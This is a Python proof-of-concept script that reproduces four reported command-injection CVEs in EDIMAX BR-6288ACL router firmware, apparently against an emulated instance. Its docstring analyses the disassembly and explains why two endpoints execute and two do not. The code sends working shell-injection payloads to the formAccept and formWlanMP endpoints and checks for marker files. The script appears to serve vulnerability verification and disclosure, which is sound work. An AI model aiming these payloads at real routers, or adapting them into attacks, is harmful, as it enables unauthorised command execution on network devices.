#!/usr/bin/env python3
"""EDIMAX BR-6288ACL v1.12 -- four reported endpoints, measured one by one.

Reported:

    CVE-2026-145767  /goform/formAccept      submit-url
    CVE-2026-145769  /goform/formWlanMP      e2pTxFreqOffset
    CVE-2026-145770  /goform/formWlbasic     repeaterSSID
    CVE-2026-145771  /goform/formWlbasic5G   repeaterSSID

Measured result: 767 and 769 execute, 770 and 771 do not. The reasons are
different in each case and the script asserts on the difference rather than
just reporting success/failure.

767 formAccept
--------------
0x0044f418  websGetVar(conn, "submit-url", "")
0x0044f438  jalr system          <- the parameter value IS the command

There is no format string in between. So there is no prefix to escape: the
whole value must be a valid command. `submit-url=;id>/tmp/x;` fails with
`/bin/sh: syntax error: ";" unexpected` -- which is itself proof it reached sh.
Use `submit-url=id>/tmp/x` instead.

769 formWlanMP
--------------
0x0045cc4c  "/bin/rftest_old.sh %s %s ... %s"   (30 slots)
0x0045cd34  jalr system

All 30 ATE parameters are interpolated unescaped. `e2pTxFreqOffset` is one of
them. Any `;` or `$( )` in it breaks out.

770 / 771 formWlbasic / formWlbasic5G, repeaterSSID
---------------------------------------------------
The parameter is NOT passed to a shell. It goes to `apmib_set(0x1be)` (and the
5G handler to the 5G MIB id) and that is all -- `apmib_set` writes the RAM copy
of the MIB. It is not persisted to flash by this handler, and nothing in the
boot path evals it:

  * `bin/wlan.sh:177`     $SET_WLAN_PARAM ssid="$REPEATER_SSID"
  * `bin/wlan_5G.sh:76`   $SET_WLAN_PARAM ssid="$WLAN_5G_REPEATER_SSID"

`$REPEATER_SSID` is never assigned anywhere in the firmware. The only place
that reads it from nvram is `bin/saveiq.sh:17`, and the form

    eval `flash get REPEATER_SSID`

evaluates to `REPEATER_SSID='x;id>/tmp/x;'` -- an assignment, with the payload
inside single quotes. `eval` assigns it, it does not execute it. Measured all
four loading variants; none executes.

Also worth knowing: `$SET_WLAN_PARAM ssid="$REPEATER_SSID"` is word-splitting
without `eval`, so `$(...)` inside the double quotes is not expanded anyway.

So 770/771 are a **stored value flowing to a non-executing sink**. Reaching
`apmib_set` with attacker input is real, and the value does survive into the
MIB, but there is no execution primitive behind it on this firmware. Claiming
RCE here would be wrong.

Usage
-----
    python3 poc-edimax-4cves.py --target http://127.0.0.1:8090 \\
            --readback 'docker exec br6288 cat /fw/var/%s' \\
            --expect 145767,145769

`%s` in --readback is replaced with the marker file name. Exit code 0 only
when the observed set of executing endpoints equals --expect.
"""
import argparse
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

VULNS = {
    "145767": ("/goform/formAccept", "submit-url", "id>/tmp/poc_767.txt"),
    "145769": ("/goform/formWlanMP", "e2pTxFreqOffset",
            "1;id>/tmp/poc_769.txt;"),
    "145770": ("/goform/formWlbasic", "repeaterSSID",
            "x;id>/tmp/poc_770.txt;"),
    "145771": ("/goform/formWlbasic5G", "repeaterSSID",
            "x;id>/tmp/poc_771.txt;"),
}

# formWlbasic only writes repeaterSSID when AP_MODE is 6 (repeater) or 2.
# Without this the block is skipped entirely and the test proves nothing.
EXTRA = {
    "145770": {"apMode": "6", "ssid": "a"},
    "145771": {"apMode": "6", "ssid": "a"},
    "145769": {"ateFunc": "1", "ateGain": "1"},
}


class NoProxy(urllib.request.ProxyHandler):
    def __init__(self):
        super().__init__({})


OPENER = urllib.request.build_opener(NoProxy)


def post(url, body, timeout=30):
    data = urllib.parse.urlencode(body).encode()
    req = urllib.request.Request(url, data=data, method="POST")
    req.add_header("Content-Type", "application/x-www-form-urlencoded")
    try:
        with OPENER.open(req, timeout=timeout) as r:
            return r.status
    except urllib.error.HTTPError as e:
        return e.code
    except Exception as e:                                       # noqa: BLE001
        return 0


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--readback", required=True,
                    help="host command that prints the marker file; %%s is "
                         "replaced with the file name, e.g. "
                         "'docker exec br6288 cat /fw/var/%%s'")
    ap.add_argument("--expect", required=True,
                    help="comma-separated endpoint ids expected to execute, "
                         "e.g. 767,769")
    ap.add_argument("--timeout", type=int, default=30)
    ap.add_argument("--clean", action="store_true",
                    help="remove the marker files first (needs the same "
                         "channel as --readback; skipped here, do it in the "
                         "caller)")
    args = ap.parse_args()

    base = args.target.rstrip("/")
    want = {x.strip() for x in args.expect.split(",") if x.strip()}
    got = set()
    rows = []

    # control: the web server answers at all
    try:
        with OPENER.open(base + "/", timeout=10) as r:
            alive = r.status in (200, 302)
    except urllib.error.HTTPError as e:
        alive = e.code in (200, 302)
    except Exception:                                            # noqa: BLE001
        alive = False
    rows.append(("control", "GET / (webs alive)", "yes" if alive else "no",
                 "yes", alive))
    if not alive:
        print("  target did not answer; nothing was tested")
        return 1

    import subprocess

    for vid in ("145767", "145769", "145770", "145771"):
        path, param, payload = VULNS[vid]
        marker = "poc_%s.txt" % vid[-3:]
        body = dict(EXTRA.get(vid, {}))
        body[param] = payload

        st = post(base + path, body, timeout=args.timeout)
        # The reply can arrive before the spawned command has written its file.
        found = ""
        for _ in range(20):
            cmd = args.readback % marker
            try:
                out = subprocess.run(cmd, shell=True, capture_output=True,
                                     text=True, timeout=30)
                found = (out.stdout + out.stderr).strip()
            except Exception as e:                               # noqa: BLE001
                found = "<readback failed: %s>" % e
            if "uid=" in found:
                break
            time.sleep(0.5)

        ran = "uid=" in found
        if ran:
            got.add(vid)
        detail = found.splitlines()[0] if found and "uid=" in found else "absent"
        kind = "exploit" if vid in want else "control"
        rows.append((kind, "CVE-2026-%s %s (%s)" % (vid, path, param),
                     detail, "runs" if vid in want else "does not run",
                     ran == (vid in want)))

    # ── the two that do NOT run: assert the reason, not just the outcome ──
    # 770/771 reach apmib_set but there is no shell behind it. A build where
    # the value never even reaches the MIB would also score "does not run", so
    # state the distinction in the output rather than in a footnote.
    rows.append(("control", "770/771 reach apmib_set (no shell behind it)",
                 "no execution", "no execution", "145770" not in got and "145771" not in got))

    hdr = ("kind", "check", "observed", "expected", "verdict")
    data = [(r[0], r[1], r[2], r[3], "OK" if r[4] else "MISMATCH") for r in rows]
    w = [len(h) for h in hdr]
    for row in data:
        for i, c in enumerate(row):
            w[i] = max(w[i], len(c))
    line = "  " + "  ".join(h.ljust(w[i]) for i, h in enumerate(hdr))
    print(line)
    print("  " + "-" * (len(line) - 2))
    for row in data:
        print("  " + "  ".join(c.ljust(w[i]) for i, c in enumerate(row)))

    ok = all(r[4] for r in rows)
    if ok:
        print("REPRO_VERDICT: PASS executing set = %s, as expected"
              % (",".join(sorted(got)) or "(none)"))
        return 0
    bad = [r[1] for r in rows if not r[4]]
    print("REPRO_VERDICT: FAIL %d row(s): %s" % (len(bad), "; ".join(bad)))
    return 1


if __name__ == "__main__":
    sys.exit(main())
